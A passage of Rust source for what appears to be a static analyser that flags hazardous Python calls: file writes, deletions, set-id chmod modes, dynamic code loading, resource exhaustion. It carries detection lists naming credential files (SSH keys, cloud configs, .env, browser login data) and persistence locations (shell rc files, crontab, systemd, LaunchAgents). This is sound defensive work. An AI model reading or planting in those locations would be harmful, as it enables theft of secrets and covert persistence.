            && nested_close > cursor
        {
            cursor = nested_close + 1;
            continue;
        }
        if token_is(tokens, cursor, ",") {
            if start < cursor {
                args.push(start..cursor);
            }
            start = cursor + 1;
        }
        cursor += 1;
    }
    if start < close {
        args.push(start..close);
    }
    args
}

fn push_unique_callee(out: &mut Vec<(String, bool)>, name: String, indirect: bool) {
    if out.len() < MAX_BINDING_VALUES && !out.iter().any(|(n, ind)| *n == name && *ind == indirect)
    {
        out.push((name, indirect));
    }
}

fn push_unique_str(out: &mut Vec<String>, val: String) {
    if out.len() < MAX_BINDING_VALUES && !out.contains(&val) {
        out.push(val);
    }
}

fn infer_callees(
    open: usize,
    tokens: &[Token],
    pairs: &[Option<usize>],
    aliases: &AliasMap,
    constants: &ConstantMap,
    depth: usize,
) -> Vec<(String, bool)> {
    if depth > MAX_NESTING_DEPTH || open == 0 {
        return Vec::new();
    }
    let Some(previous) = previous_significant(tokens, open) else {
        return Vec::new();
    };
    let mut out: Vec<(String, bool)> = Vec::new();
    if token_is(tokens, previous, ")") {
        let Some(inner_open) = pairs.get(previous).copied().flatten() else {
            return Vec::new();
        };
        if inner_open >= previous {
            return Vec::new();
        }
        let inner_callees = infer_callees(inner_open, tokens, pairs, aliases, constants, depth + 1);
        let is_getattr = inner_callees.iter().any(|(inner_name, _)| {
            canonical_names(inner_name, aliases)
                .iter()
                .any(|c| c == "getattr" || c == "builtins.getattr")
        });
        let inner_args = split_args(inner_open, previous, tokens, pairs);
        if is_getattr && inner_args.len() >= 2 {
            let modules = module_expressions(
                tokens,
                pairs,
                aliases,
                constants,
                inner_args[0].clone(),
                depth + 1,
            );
            let attrs = constant_strings(tokens, inner_args[1].clone(), constants);
            for module in &modules {
                for attribute in &attrs {
                    push_unique_callee(&mut out, format!("{module}.{attribute}"), true);
                }
            }
        }
        return out;
    }
    if !tokens
        .get(previous)
        .is_some_and(|t| t.kind == TokenKind::Identifier)
    {
        return Vec::new();
    }

    let mut name = tokens[previous].text.clone();
    let mut cursor = previous;
    while let Some(dot) = previous_significant(tokens, cursor) {
        if !token_is(tokens, dot, ".") {
            break;
        }
        let Some(prefix) = previous_significant(tokens, dot) else {
            break;
        };
        if tokens
            .get(prefix)
            .is_some_and(|t| t.kind == TokenKind::Identifier)
        {
            name = format!("{}.{}", tokens[prefix].text, name);
            cursor = prefix;
        } else if token_is(tokens, prefix, ")") {
            let Some(nested_open) = pairs.get(prefix).copied().flatten() else {
                return Vec::new();
            };
            if nested_open >= prefix {
                break;
            }
            let receivers = module_expressions(
                tokens,
                pairs,
                aliases,
                constants,
                nested_open..prefix + 1,
                depth + 1,
            );
            if receivers.is_empty() {
                if is_path_method(&name) {
                    push_unique_callee(&mut out, format!("Path.{name}"), false);
                }
                return out;
            }
            for receiver in receivers {
                let indirect = receiver != "Path" && receiver != "pathlib.Path";
                push_unique_callee(&mut out, format!("{receiver}.{name}"), indirect);
            }
            return out;
        } else {
            break;
        }
    }
    for resolved in canonical_names(&name, aliases) {
        push_unique_callee(&mut out, resolved, false);
    }
    out
}

fn callable_expressions(
    tokens: &[Token],
    pairs: &[Option<usize>],
    aliases: &AliasMap,
    constants: &ConstantMap,
    expression: Range<usize>,
) -> Vec<String> {
    let trimmed = trim_parentheses(tokens, pairs, trim_newlines(tokens, expression));
    if let (Some(dotted), end) = read_dotted_ident(tokens, trimmed.start)
        && end == trimmed.end
    {
        return canonical_names(&dotted, aliases);
    }
    module_expressions(tokens, pairs, aliases, constants, trimmed, 0)
}

fn module_expressions(
    tokens: &[Token],
    pairs: &[Option<usize>],
    aliases: &AliasMap,
    constants: &ConstantMap,
    expression: Range<usize>,
    depth: usize,
) -> Vec<String> {
    if depth > MAX_NESTING_DEPTH || expression.is_empty() {
        return Vec::new();
    }
    let expression = trim_newlines(tokens, expression);
    let expression = trim_parentheses(tokens, pairs, expression);
    let expression = trim_newlines(tokens, expression);
    if expression.len() == 1 && tokens[expression.start].kind == TokenKind::Identifier {
        return canonical_names(&tokens[expression.start].text, aliases);
    }
    let mut out = Vec::new();
    for open in expression.clone() {
        if !token_is(tokens, open, "(") {
            continue;
        }
        let Some(close) = pairs.get(open).copied().flatten() else {
            continue;
        };
        if close >= expression.end || close < open {
            continue;
        }
        let callees = infer_callees(open, tokens, pairs, aliases, constants, depth + 1);
        if callees.is_empty() {
            return out;
        }
        let args = split_args(open, close, tokens, pairs);
        for (name, _) in callees {
            for canonical in canonical_names(&name, aliases) {
                if canonical == "Path" || canonical == "pathlib.Path" {
                    push_unique_str(&mut out, "Path".to_owned());
                } else if matches!(
                    canonical.as_str(),
                    "__import__" | "builtins.__import__" | "importlib.import_module"
                ) && let Some(first) = args.first()
                {
                    for imported in constant_strings(tokens, first.clone(), constants) {
                        push_unique_str(&mut out, imported);
                    }
                }
            }
        }
        if !out.is_empty() {
            return out;
        }
    }
    out
}

fn is_path_method(name: &str) -> bool {
    matches!(
        name,
        "read_text"
            | "read_bytes"
            | "write_text"
            | "write_bytes"
            | "unlink"
            | "rmdir"
            | "touch"
            | "mkdir"
            | "chmod"
            | "lchmod"
    )
}

fn has_obvious_unbounded_loop(tokens: &[Token]) -> bool {
    (0..tokens.len().saturating_sub(2)).any(|index| {
        token_is(tokens, index, "while")
            && (token_is(tokens, index + 1, "True")
                || (tokens[index + 1].kind == TokenKind::Number
                    && numeric_value(&tokens[index + 1].text) == 1))
            && token_is(tokens, index + 2, ":")
    })
}

fn trim_parentheses(
    tokens: &[Token],
    pairs: &[Option<usize>],
    mut range: Range<usize>,
) -> Range<usize> {
    loop {
        if range.end <= range.start + 1
            || !token_is(tokens, range.start, "(")
            || pairs.get(range.start).copied().flatten() != Some(range.end - 1)
        {
            break;
        }
        range = range.start + 1..range.end - 1;
    }
    range
}

fn trim_newlines(tokens: &[Token], mut range: Range<usize>) -> Range<usize> {
    while range.start < range.end && tokens[range.start].kind == TokenKind::Newline {
        range.start += 1;
    }
    while range.start < range.end && tokens[range.end - 1].kind == TokenKind::Newline {
        range.end -= 1;
    }
    range
}

fn previous_significant(tokens: &[Token], before: usize) -> Option<usize> {
    (0..before)
        .rev()
        .find(|index| tokens[*index].kind != TokenKind::Newline)
}

fn push_normalized_canonical(out: &mut Vec<String>, candidate: String) {
    let normalized = if let Some(rest) = candidate.strip_prefix("__builtins__.") {
        format!("builtins.{rest}")
    } else if candidate == "__builtins__" {
        "builtins".to_owned()
    } else {
        candidate
    };
    push_unique_str(out, normalized);
}

fn canonical_names(name: &str, aliases: &AliasMap) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(values) = aliases.get(name) {
        for value in values {
            push_normalized_canonical(&mut out, value.clone());
        }
        return out;
    }
    if let Some((prefix, suffix)) = name.split_once('.')
        && let Some(modules) = aliases.get(prefix)
    {
        for module in modules {
            push_normalized_canonical(&mut out, format!("{module}.{suffix}"));
        }
        return out;
    }
    push_normalized_canonical(&mut out, name.to_owned());
    out
}

fn constant_strings(tokens: &[Token], range: Range<usize>, constants: &ConstantMap) -> Vec<String> {
    let Some(selected) = tokens.get(range) else {
        return Vec::new();
    };
    let mut values = vec![String::new()];
    let mut found = false;
    let mut index = 0;
    while index < selected.len() {
        let token = &selected[index];
        match token.kind {
            TokenKind::String => {
                let piece = decode_simple_escapes(&token.text);
                for v in &mut values {
                    v.push_str(&piece);
                }
                found = true;
            }
            TokenKind::Identifier => {
                if matches!(
                    token.text.as_str(),
                    "r" | "R" | "b" | "B" | "u" | "U" | "f" | "F" | "fr" | "rf" | "br" | "rb"
                ) && selected
                    .get(index + 1)
                    .is_some_and(|next| next.kind == TokenKind::String)
                {
                    let piece = if matches!(
                        token.text.to_ascii_lowercase().as_str(),
                        "r" | "fr" | "rf" | "br" | "rb"
                    ) {
                        selected[index + 1].text.clone()
                    } else {
                        decode_simple_escapes(&selected[index + 1].text)
                    };
                    for v in &mut values {
                        v.push_str(&piece);
                    }
                    found = true;
                    index += 2;
                    continue;
                }
                if let Some(bound_vals) = constants.get(&token.text)
                    && !bound_vals.is_empty()
                {
                    let mut expanded = Vec::new();
                    'outer: for base in &values {
                        for piece in bound_vals {
                            let mut next = base.clone();
                            next.push_str(piece);
                            if !expanded.contains(&next) {
                                expanded.push(next);
                                if expanded.len() >= MAX_BINDING_VALUES {
                                    break 'outer;
                                }
                            }
                        }
                    }
                    values = expanded;
                    found = true;
                } else {
                    return Vec::new();
                }
            }
            TokenKind::Symbol if token.text == "+" || token.text == "(" || token.text == ")" => {}
            TokenKind::Newline => {}
            _ => return Vec::new(),
        }
        index += 1;
    }
    if found { values } else { Vec::new() }
}

fn constant_string(
    tokens: &[Token],
    range: Range<usize>,
    constants: &ConstantMap,
) -> Option<String> {
    constant_strings(tokens, range, constants)
        .into_iter()
        .next()
}

fn decode_simple_escapes(raw: &str) -> String {
    let mut output = String::with_capacity(raw.len());
    let chars = raw.chars().collect::<Vec<_>>();
    let mut index = 0;
    while index < chars.len() {
        if chars[index] != '\\' {
            output.push(chars[index]);
            index += 1;
            continue;
        }
        let Some(&escaped) = chars.get(index + 1) else {
            output.push('\\');
            break;
        };
        if escaped == '\n' {
            index += 2;
            continue;
        }
        if escaped == '\r' {
            index += if chars.get(index + 2) == Some(&'\n') {
                3
            } else {
                2
            };
            continue;
        }
        match escaped {
            'n' => output.push('\n'),
            'r' => output.push('\r'),
            't' => output.push('\t'),
            'a' => output.push('\u{0007}'),
            'b' => output.push('\u{0008}'),
            'f' => output.push('\u{000c}'),
            'v' => output.push('\u{000b}'),
            '\\' => output.push('\\'),
            '\'' => output.push('\''),
            '"' => output.push('"'),
            'x' | 'u' | 'U' => {
                let digits = match escaped {
                    'x' => 2,
                    'u' => 4,
                    _ => 8,
                };
                if let Some(value) = decode_hex_escape(&chars, index + 2, digits) {
                    output.push(value);
                    index += digits + 2;
                    continue;
                }
                output.push('\\');
                output.push(escaped);
            }
            '0'..='7' => {
                let mut end = index + 1;
                while end < chars.len() && end < index + 4 && matches!(chars[end], '0'..='7') {
                    end += 1;
                }
                let digits = chars[index + 1..end].iter().collect::<String>();
                if let Ok(value) = u32::from_str_radix(&digits, 8)
                    && let Some(value) = char::from_u32(value)
                {
                    output.push(value);
                    index = end;
                    continue;
                }
                output.push('\\');
                output.push(escaped);
            }
            other => {
                output.push('\\');
                output.push(other);
            }
        }
        index += 2;
    }
    output
}

fn decode_hex_escape(chars: &[char], start: usize, digits: usize) -> Option<char> {
    let end = start.checked_add(digits)?;
    let value = chars.get(start..end)?.iter().collect::<String>();
    u32::from_str_radix(&value, 16)
        .ok()
        .and_then(char::from_u32)
}

fn is_write_call(call: &CallSite, tokens: &[Token], constants: &ConstantMap) -> bool {
    let name = call.name.as_str();
    if matches!(
        name,
        "open" | "builtins.open" | "io.open" | "pathlib.Path.open" | "Path.open"
    ) {
        let mode_index = if matches!(name, "pathlib.Path.open" | "Path.open") {
            0
        } else {
            1
        };
        return mode_argument(call, mode_index, tokens).is_some_and(|arg| {
            constant_strings(tokens, arg, constants)
                .iter()
                .any(|value| {
                    value
                        .chars()
                        .any(|flag| matches!(flag, 'w' | 'a' | 'x' | '+'))
                })
        });
    }
    if name == "os.open" {
        return call.args.get(1).is_some_and(|arg| {
            tokens[arg.clone()].iter().any(|token| {
                token.kind == TokenKind::Identifier
                    && matches!(
                        token.text.as_str(),
                        "O_CREAT" | "O_TRUNC" | "O_WRONLY" | "O_RDWR"
                    )
            })
        });
    }
    matches!(
        name,
        "Path.write_text"
            | "pathlib.Path.write_text"
            | "Path.write_bytes"
            | "pathlib.Path.write_bytes"
            | "Path.touch"
            | "pathlib.Path.touch"
            | "Path.mkdir"
            | "pathlib.Path.mkdir"
            | "os.makedirs"
            | "os.mkdir"
            | "shutil.copyfile"
            | "shutil.copy2"
            | "shutil.copy"
    )
}

/// U25-R2 (review #13474/#13498, review #13491): a chmod-family call whose
/// mode could set a set-id bit, so the call is reviewed. Without a judge in
/// the loop a set-id mode set from Python was a heuristic Allow.
///
/// - `shutil.copymode`/`copystat` copy a mode from a file the call does not
///   show: always. A from-import binds to `shutil.*`; the bare names cover
///   a name the analysis cannot bind (`from shutil import *`).
/// - `chmod`/`lchmod`/`fchmod`, by each form's own binding (Coordinator
///   #13495): the module functions (`os.*`, `posix.*`, `nt.*`, aliases
///   included) take one positional argument before the mode, the `Path`
///   methods none; `mode=` is the keyword. A call that does not bind exactly
///   that way (a `*`/`**` argument, a missing, duplicate or extra argument,
///   `path=` given by keyword) is reviewed. A form the analysis cannot name
///   (an unbound bare name, a method on an unknown object such as `p.chmod`) is
///   clear only when every argument that could be the mode is a proven
///   literal without set-id bits.
///
/// A literal mode without set-id bits (`0o600`, `0o755`, the sticky bit
/// alone) is not reviewed; any mode [`literal_mode`] does not resolve is (a
/// name, `stat.*`, arithmetic, a call, a variable even when it holds a
/// constant). Only this reason is decided here: other hazards on the same
/// source are added on their own.
fn is_setid_mode_call(call: &CallSite, tokens: &[Token]) -> bool {
    const SET_ID_BITS: u128 = 0o6000;
    if call.from_import_fallback {
        return false;
    }
    let name = call.name.as_str();
    if matches!(
        name,
        "shutil.copymode" | "shutil.copystat" | "copymode" | "copystat"
    ) {
        return true;
    }
    let (qualifier, member) = match name.rsplit_once('.') {
        Some((qualifier, member)) => (Some(qualifier), member),
        None => (None, name),
    };
    if !matches!(member, "chmod" | "lchmod" | "fchmod") {
        return false;
    }
    if call
        .args
        .iter()
        .any(|arg| is_star_argument(tokens, arg.clone()))
    {
        return true;
    }
    let keyword_mode = call
        .args
        .iter()
        .find_map(|arg| keyword_argument_value(tokens, arg.clone(), "mode"));
    let positional: Vec<Range<usize>> = call
        .args
        .iter()
        .filter(|arg| !is_keyword_argument((*arg).clone(), tokens))
        .cloned()
        .collect();
    let before_mode = match qualifier {
        Some("os" | "posix" | "nt") => Some(1),
        Some("Path" | "pathlib.Path") => Some(0),
        _ => None,
    };
    let candidates: Vec<Range<usize>> = match (before_mode, keyword_mode) {
        (Some(before), Some(mode)) if positional.len() == before => vec![mode],
        (Some(before), None) if positional.len() == before + 1 => {
            vec![positional[before].clone()]
        }
        (Some(_), _) => return true,
        (None, keyword_mode) => positional.into_iter().chain(keyword_mode).collect(),
    };
    candidates.is_empty()
        || candidates
            .into_iter()
            .any(|mode| literal_mode(tokens, mode, 0).is_none_or(|bits| bits & SET_ID_BITS != 0))
}

/// A `*args` or `**kwargs` argument.
fn is_star_argument(tokens: &[Token], range: Range<usize>) -> bool {
    let range = trim_newlines(tokens, range);
    range.start < range.end
        && tokens[range.start].kind == TokenKind::Symbol
        && matches!(tokens[range.start].text.as_str(), "*" | "**")
}

/// The value of a mode built only from non-negative integer literals joined
/// by `|`, each piece optionally parenthesised (Coordinator #13495: integer
/// literals and literal bitwise OR only). None for anything else (a name, a
/// call, arithmetic, `&`, `~`, a sign, a malformed or oversized literal),
/// which the caller treats as possibly set-id.
fn literal_mode(tokens: &[Token], range: Range<usize>, depth: usize) -> Option<u128> {
    if depth > MAX_NESTING_DEPTH {
        return None;
    }
    let range = trim_newlines(tokens, range);
    let mut pieces = Vec::new();
    let mut nesting = 0usize;
    let mut start = range.start;
    for index in range.clone() {
        match tokens[index].text.as_str() {
            "(" | "[" | "{" if tokens[index].kind == TokenKind::Symbol => nesting += 1,
            ")" | "]" | "}" if tokens[index].kind == TokenKind::Symbol => {
                nesting = nesting.checked_sub(1)?;
            }
            "|" if tokens[index].kind == TokenKind::Symbol && nesting == 0 => {
                pieces.push(start..index);
                start = index + 1;
            }
            _ => {}
        }
    }
    pieces.push(start..range.end);
    let mut bits = 0u128;
    for piece in pieces {
        let piece = trim_newlines(tokens, piece);
        if piece.is_empty() {
            return None;
        }
        let parenthesised = token_is(tokens, piece.start, "(")
            && token_is(tokens, piece.end - 1, ")")
            && pair_close(tokens, piece.start) == Some(piece.end - 1);
        let value = if parenthesised {
            literal_mode(tokens, piece.start + 1..piece.end - 1, depth + 1)?
        } else if piece.len() == 1 && tokens[piece.start].kind == TokenKind::Number {
            match parse_integer_literal(&tokens[piece.start].text)? {
                IntegerValue::Finite(value) => u128::try_from(value).ok()?,
                IntegerValue::Large => return None,
            }
        } else {
            return None;
        };
        bits |= value;
    }
    Some(bits)
}

/// The index of the `)` that closes the `(` at `open`, by symbol nesting.
fn pair_close(tokens: &[Token], open: usize) -> Option<usize> {
    let mut nesting = 0usize;
    for (index, token) in tokens.iter().enumerate().skip(open) {
        if token.kind != TokenKind::Symbol {
            continue;
        }
        match token.text.as_str() {
            "(" | "[" | "{" => nesting += 1,
            ")" | "]" | "}" => {
                nesting = nesting.checked_sub(1)?;
                if nesting == 0 {
                    return Some(index);
                }
            }
            _ => {}
        }
    }
    None
}

fn is_delete_call(name: &str) -> bool {
    matches!(
        name,
        "os.remove"
            | "os.unlink"
            | "os.rmdir"
            | "os.removedirs"
            | "shutil.rmtree"
            | "Path.unlink"
            | "pathlib.Path.unlink"
            | "Path.rmdir"
            | "pathlib.Path.rmdir"
    )
}

fn is_file_read_call(name: &str) -> bool {
    matches!(
        name,
        "open"
            | "builtins.open"
            | "io.open"
            | "os.open"
            | "os.read"
            | "Path.read_text"
            | "pathlib.Path.read_text"
            | "Path.read_bytes"
            | "pathlib.Path.read_bytes"
            | "Path.open"
            | "pathlib.Path.open"
            | "dotenv_values"
    )
}

fn is_credential_read(
    call: &CallSite,
    tokens: &[Token],
    pairs: &[Option<usize>],
    constants: &ConstantMap,
) -> bool {
    if !matches!(
        call.name.as_str(),
        "open"
            | "builtins.open"
            | "io.open"
            | "os.open"
            | "Path.read_text"
            | "pathlib.Path.read_text"
            | "Path.read_bytes"
            | "pathlib.Path.read_bytes"
            | "Path.open"
            | "pathlib.Path.open"
            | "dotenv_values"
    ) {
        return false;
    }
    let path_expression = call_path_expression(call, tokens, pairs);
    let literal_credential_path = path_expression.as_ref().is_some_and(|range| {
        constant_strings(tokens, range.clone(), constants)
            .iter()
            .any(|value| is_credential_path(value))
    });
    let indexed_credential_path = path_expression.as_ref().is_some_and(|range| {
        tokens[range.clone()].iter().any(|token| token.text == "[")
            && tokens.iter().any(|token| {
                token.kind == TokenKind::String
                    && is_credential_path(&decode_simple_escapes(&token.text))
            })
    });
    if !literal_credential_path && !indexed_credential_path {
        return false;
    }
    // R22-Y-06: `os.open` reads unless flags request write-only (`O_WRONLY` without `O_RDWR`).
    if call.name == "os.open" {
        if let Some(flags_arg) = call.args.get(1) {
            let has_wronly = tokens[flags_arg.clone()]
                .iter()
                .any(|t| t.kind == TokenKind::Identifier && t.text == "O_WRONLY");
            let has_rdwr = tokens[flags_arg.clone()]
                .iter()
                .any(|t| t.kind == TokenKind::Identifier && t.text == "O_RDWR");
            if has_wronly && !has_rdwr {
                return false;
            }
        }
        return true;
    }
    let mode_index = if matches!(call.name.as_str(), "Path.open" | "pathlib.Path.open") {
        0
    } else {
        1
    };
    if matches!(
        call.name.as_str(),
        "open" | "builtins.open" | "io.open" | "Path.open" | "pathlib.Path.open"
    ) && let Some(mode_range) = mode_argument(call, mode_index, tokens)
    {
        let modes = constant_strings(tokens, mode_range, constants);
        if !modes.is_empty()
            && modes
                .iter()
                .all(|mode| mode.chars().any(|flag| matches!(flag, 'w' | 'a' | 'x')))
        {
            return false;
        }
    }
    true
}

/// Resolve the `mode` argument of an `open`-family call (R22-Y-05):
/// prefers explicit `mode=...` keyword argument, falling back to positional
/// `mode_index` ONLY when that argument is not a different keyword arg
/// (such as `encoding="w"`).
fn mode_argument(call: &CallSite, mode_index: usize, tokens: &[Token]) -> Option<Range<usize>> {
    for arg in &call.args {
        if let Some(val) = keyword_argument_value(tokens, arg.clone(), "mode") {
            return Some(val);
        }
    }
    let positional = call.args.get(mode_index)?;
    if is_keyword_argument(positional.clone(), tokens) {
        None
    } else {
        Some(positional.clone())
    }
}

#[allow(dead_code)]
fn keyword_value(range: Range<usize>, tokens: &[Token]) -> Option<Range<usize>> {
    let significant = range
        .clone()
        .filter(|index| tokens[*index].kind != TokenKind::Newline)
        .collect::<Vec<_>>();
    if significant.len() >= 3
        && tokens[significant[0]].kind == TokenKind::Identifier
        && token_is(tokens, significant[1], "=")
    {
        (tokens[significant[0]].text == "mode").then_some(significant[2]..range.end)
    } else {
        Some(range)
    }
}

fn call_path_expression(
    call: &CallSite,
    tokens: &[Token],
    pairs: &[Option<usize>],
) -> Option<Range<usize>> {
    if call.name.starts_with("Path.") || call.name.starts_with("pathlib.Path.") {
        let previous = previous_significant(tokens, call.open)?;
        if call.indirect && token_is(tokens, previous, ")") {
            let getter_close = previous;
            let getter_open = pairs.get(getter_close).copied().flatten()?;
            let receiver = split_args(getter_open, getter_close, tokens, pairs)
                .first()?
                .clone();
            return path_constructor_argument(tokens, pairs, receiver);
        }
        let dot = previous_significant(tokens, previous)?;
        if !token_is(tokens, dot, ".") {
            return None;
        }
        let receiver_close = previous_significant(tokens, dot)?;
        let receiver_open = pairs.get(receiver_close).copied().flatten()?;
        if receiver_open >= receiver_close {
            return None;
        }
        return path_constructor_argument(tokens, pairs, receiver_open..receiver_close + 1);
    }
    if matches!(
        call.name.as_str(),
        "open"
            | "builtins.open"
            | "io.open"
            | "os.open"
            | "os.remove"
            | "os.unlink"
            | "os.rmdir"
            | "os.removedirs"
            | "shutil.rmtree"
            | "shutil.copyfile"
            | "shutil.copy2"
            | "shutil.copy"
            | "dotenv_values"
            | "os.mkdir"
            | "os.makedirs"
    ) {
        let path_index = if matches!(
            call.name.as_str(),
            "shutil.copyfile" | "shutil.copy2" | "shutil.copy"
        ) {
            1
        } else {
            0
        };
        return call.args.get(path_index).cloned();
    }
    None
}

fn path_constructor_argument(
    tokens: &[Token],
    pairs: &[Option<usize>],
    receiver: Range<usize>,
) -> Option<Range<usize>> {
    for index in receiver.clone() {
        if tokens
            .get(index)
            .is_some_and(|token| token.kind == TokenKind::Identifier)
            && token_is(tokens, index + 1, "(")
        {
            let open = index + 1;
            let close = pairs.get(open).copied().flatten()?;
            if close < receiver.end {
                return split_args(open, close, tokens, pairs).first().cloned();
            }
        }
    }
    Some(receiver)
}

fn is_credential_path(path: &str) -> bool {
    let path = path.to_ascii_lowercase().replace('\\', "/");
    [
        ".env",
        ".aws/",
        ".ssh/",
        ".kube/",
        ".azure/",
        ".config/gcloud",
        "credentials",
        "credential",
        "id_rsa",
        "id_ed25519",
        "netrc",
        ".npmrc",
        ".pypirc",
        "keychain",
        "login data",
        "secrets",
        "secret.",
        "token",
    ]
    .iter()
    .any(|needle| path.contains(needle))
}

fn is_persistence_path(path: &str) -> bool {
    let path = path.to_ascii_lowercase().replace('\\', "/");
    [
        ".bashrc",
        ".bash_profile",
        ".zshrc",
        ".zprofile",
        ".zlogin",
        ".profile",
        ".config/fish/config.fish",
        ".config/autostart/",
        "/cron",
        "crontab",
        "systemd/",
        "launchagents/",
        "/startup/",
        "sitecustomize.py",
    ]
    .iter()
    .any(|needle| path.contains(needle))
}

fn is_dynamic_code_call(name: &str) -> bool {
    matches!(
        name,
        "eval"
            | "exec"
            | "compile"
            | "builtins.eval"
            | "builtins.exec"
            | "builtins.compile"
            | "builtins.__import__"
            | "runpy.run_path"
            | "runpy.run_module"
            | "importlib.util.spec_from_file_location"
            | "SourceFileLoader"
            | "importlib.machinery.SourceFileLoader"
            | "ExtensionFileLoader"
            | "importlib.machinery.ExtensionFileLoader"
            | "ctypes.CDLL"
            | "ctypes.PyDLL"
            | "ctypes.WinDLL"
            | "ctypes.OleDLL"
            | "ctypes.cdll.LoadLibrary"
            | "ctypes.windll.LoadLibrary"
            | "ctypes.oledll.LoadLibrary"
            | "ctypes.pydll.LoadLibrary"
            | "ctypes.windll"
            | "marshal.loads"
            | "marshal.load"
            | "pickle.loads"
            | "pickle.load"
            | "_pickle.loads"
            | "_pickle.load"
            | "types.FunctionType"
            | "types.CodeType"
            | "operator.attrgetter"
            | "operator.methodcaller"
    ) || name.starts_with("ctypes.windll.")
        || name.starts_with("ctypes.cdll.")
        || name.starts_with("ctypes.oledll.")
        || name.starts_with("ctypes.pydll.")
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ResourceAssessment {
    Clear,
    Hazard,
    Incomplete,
}

const LARGE_RESOURCE_SIZE: i128 = 1_000_000_000;

fn assess_resource_exhaustion_call(
    name: &str,
    tokens: &[Token],
    args: &[Range<usize>],
) -> ResourceAssessment {
    if matches!(name, "os.fork" | "os.forkpty" | "fork" | "forkpty") {
        return ResourceAssessment::Hazard;
    }
    if name == "range" {
        // R22-Y-08: Evaluate both start and stop so `range(1e9, 0, -1)` is caught.
        if args.len() >= 2 {
            let start_val = evaluate_integer_expression(&tokens[args[0].clone()]);
            let stop_val = evaluate_integer_expression(&tokens[args[1].clone()]);
            return match (start_val, stop_val) {
                (Some(IntegerValue::Finite(s)), Some(IntegerValue::Finite(e))) => {
                    let span = e.saturating_sub(s).saturating_abs();
                    if span >= LARGE_RESOURCE_SIZE {
                        ResourceAssessment::Hazard
                    } else {
                        ResourceAssessment::Clear
                    }
                }
                (Some(IntegerValue::Large), _) | (_, Some(IntegerValue::Large)) => {
                    ResourceAssessment::Hazard
                }
                _ => {
                    let a = assess_resource_size_expression(&tokens[args[0].clone()]);
                    let b = assess_resource_size_expression(&tokens[args[1].clone()]);
                    if a == ResourceAssessment::Hazard || b == ResourceAssessment::Hazard {
                        ResourceAssessment::Hazard
                    } else if a == ResourceAssessment::Incomplete
                        || b == ResourceAssessment::Incomplete
                    {
                        ResourceAssessment::Incomplete
                    } else {
                        ResourceAssessment::Clear
                    }
                }
            };
        }
        if let Some(arg) = args.first() {
            return assess_resource_size_expression(&tokens[arg.clone()]);
        }
        return ResourceAssessment::Clear;
    }
    if matches!(name, "bytes" | "bytearray")
        && let Some(arg) = args.first()
    {
        return assess_resource_size_expression(&tokens[arg.clone()]);
    }
    if name == "multiprocessing.Pool"
        && let Some(arg) = args.first()
    {
        return if tokens[arg.clone()]
            .iter()
            .any(|token| token.kind == TokenKind::Number && numeric_value(&token.text) >= 1024)
        {
            ResourceAssessment::Hazard
        } else {
            ResourceAssessment::Clear
        };
    }
    ResourceAssessment::Clear
}

fn assess_resource_size_expression(tokens: &[Token]) -> ResourceAssessment {
    if let Some(value) = evaluate_integer_expression(tokens) {
        return match value {
            IntegerValue::Large => ResourceAssessment::Hazard,
            IntegerValue::Finite(value) if value >= LARGE_RESOURCE_SIZE => {
                ResourceAssessment::Hazard
            }
            IntegerValue::Finite(_) => ResourceAssessment::Clear,
        };
    }
    if contains_arithmetic_operator(tokens)
        || tokens.iter().any(|token| token.kind != TokenKind::Newline)
    {
        ResourceAssessment::Incomplete
    } else {
        ResourceAssessment::Clear
    }
}

fn assess_sequence_repetitions(tokens: &[Token], pairs: &[Option<usize>]) -> ResourceAssessment {
    let mut overall = ResourceAssessment::Clear;
    for index in 0..tokens.len() {
        let mut repeated_sequence_end = None;
        if tokens[index].kind == TokenKind::String {
            repeated_sequence_end = Some(index + 1);
        } else if matches!(tokens[index].text.as_str(), "[" | "{" | "(")
            && let Some(close) = pairs.get(index).copied().flatten()
            && close > index
            && is_sequence_literal(tokens, pairs, index..close + 1, 0)
        {
            repeated_sequence_end = Some(close + 1);
        }
        let Some(end) = repeated_sequence_end else {
            continue;
        };
        let Some(star) = next_non_newline(tokens, end) else {
            continue;
        };
        if !token_is(tokens, star, "*") {
            continue;
        }
        let rhs_start = star + 1;
        let rhs_end = expression_end(tokens, pairs, rhs_start);
        if rhs_start >= rhs_end {
            overall = ResourceAssessment::Incomplete;
            continue;
        }
        match assess_resource_size_expression(&tokens[rhs_start..rhs_end]) {
            ResourceAssessment::Hazard => return ResourceAssessment::Hazard,
            ResourceAssessment::Incomplete => overall = ResourceAssessment::Incomplete,
            ResourceAssessment::Clear => {}
        }
    }
    // R22-Y-08: Also detect reversed `<count> * <sequence>` (e.g. `1e9 * "x"`).
    for index in 0..tokens.len() {
        let mut repeated_sequence_start = None;
        if tokens[index].kind == TokenKind::String {
            repeated_sequence_start = Some(index);
        } else if matches!(tokens[index].text.as_str(), "[" | "{" | "(")
            && let Some(close) = pairs.get(index).copied().flatten()
            && close > index
            && is_sequence_literal(tokens, pairs, index..close + 1, 0)
        {
            repeated_sequence_start = Some(index);
        }
        let Some(seq_start) = repeated_sequence_start else {
            continue;
        };
        let Some(star) = previous_significant(tokens, seq_start) else {
            continue;
        };
        if !token_is(tokens, star, "*") {
            continue;
        }
        let lhs_start = {
            let mut cursor = star;
            while cursor > 0 {
                let prev = cursor - 1;
                if tokens[prev].kind == TokenKind::Newline
                    || matches!(
                        tokens[prev].text.as_str(),
                        ";" | "," | "=" | ":" | "[" | "{" | "return" | "yield"
                    )
                {
                    break;
                }
                if token_is(tokens, prev, "(")
                    && pairs.get(prev).copied().flatten().is_none_or(|c| c > star)
                {
                    break;
                }
                cursor = prev;
            }
            cursor
        };
        if lhs_start >= star {
            overall = ResourceAssessment::Incomplete;
            continue;
        }
        match assess_resource_size_expression(&tokens[lhs_start..star]) {
            ResourceAssessment::Hazard => return ResourceAssessment::Hazard,
            ResourceAssessment::Incomplete => overall = ResourceAssessment::Incomplete,
            ResourceAssessment::Clear => {}
        }
    }
    overall
}

fn is_sequence_literal(
    tokens: &[Token],
    pairs: &[Option<usize>],
    range: Range<usize>,
    depth: usize,
) -> bool {
    if depth > MAX_NESTING_DEPTH || range.start >= range.end {
        return false;
    }
    let range = trim_newlines(tokens, range);
    if range.start >= range.end {
        return false;
    }
    if token_is(tokens, range.start, "(")
        && pairs.get(range.start).copied().flatten() == Some(range.end - 1)
    {
        let inner = range.start + 1..range.end - 1;
        let inner = trim_newlines(tokens, inner);
        if inner.start == inner.end {
            return true;
        }
        if is_sequence_literal(tokens, pairs, inner.clone(), depth + 1) {
            return true;
        }
        if has_top_level_comma(tokens, pairs, inner) {
            return true;
